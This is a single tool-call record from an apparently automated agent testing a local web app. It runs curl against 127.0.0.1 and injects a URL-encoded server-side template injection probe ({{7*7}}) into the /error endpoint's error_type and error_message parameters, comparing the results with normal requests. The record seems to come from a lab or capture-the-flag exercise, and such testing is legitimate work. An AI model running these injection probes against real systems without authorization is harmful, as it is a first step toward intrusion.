# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"对 /error 的 error_type/error_message 注入 SSTI 基线 payload，并与正常输入对照","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"cd /tmp \u0026\u0026 for u in 'error?error_type=not_implemented.html\u0026error_message=hello' 'error?error_type=not_implemented.html\u0026error_message=%7B%7B7*7%7D%7D' 'error?error_type=%7B%7B7*7%7D%7D\u0026error_message=hi' 'error?error_type=not_implemented.html%7B%7B7*7%7D%7D\u0026error_message=hi' 'total_loan_payments?principal=10000\u0026payment=212.47\u0026term=60'; do echo \"===== $u =\"; curl -s -o /tmp/out.html -w 'HTTP %{http_code} len=%{size_download}\\n' -b cj.txt \"http://127.0.0.1:32931/$u\"; head -c 700 /tmp/out.html; echo; done","timeout":60},"identifier":"ssti_baseline_error"}
```

